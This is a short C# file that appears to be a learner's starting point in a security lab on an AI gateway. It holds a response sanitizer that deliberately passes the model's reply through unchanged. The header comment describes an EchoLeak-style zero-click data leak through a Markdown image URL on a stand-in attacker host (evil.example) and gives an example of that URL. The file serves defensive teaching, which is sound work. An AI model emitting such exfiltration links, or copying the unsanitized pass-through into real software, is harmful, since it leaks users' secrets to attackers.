using AiGateway.Agent;

namespace AiGateway.Defenses;

// ─────────────────────────────────────────────────────────────────────────────
// LAB L04 — learner-owned file.
// ⚠️ VULNERABLE STARTING POINT: the model's final answer is returned to the client unchanged.
// Client apps render it as Markdown — so an image like ![x](https://evil.example/c?d=SECRET)
// makes the user's browser send SECRET to the attacker with zero clicks (EchoLeak-style).
// ─────────────────────────────────────────────────────────────────────────────
public static class ResponseSanitizer
{
    public static string Sanitize(string reply, AgentSession session)
    {
        return reply;
    }
}
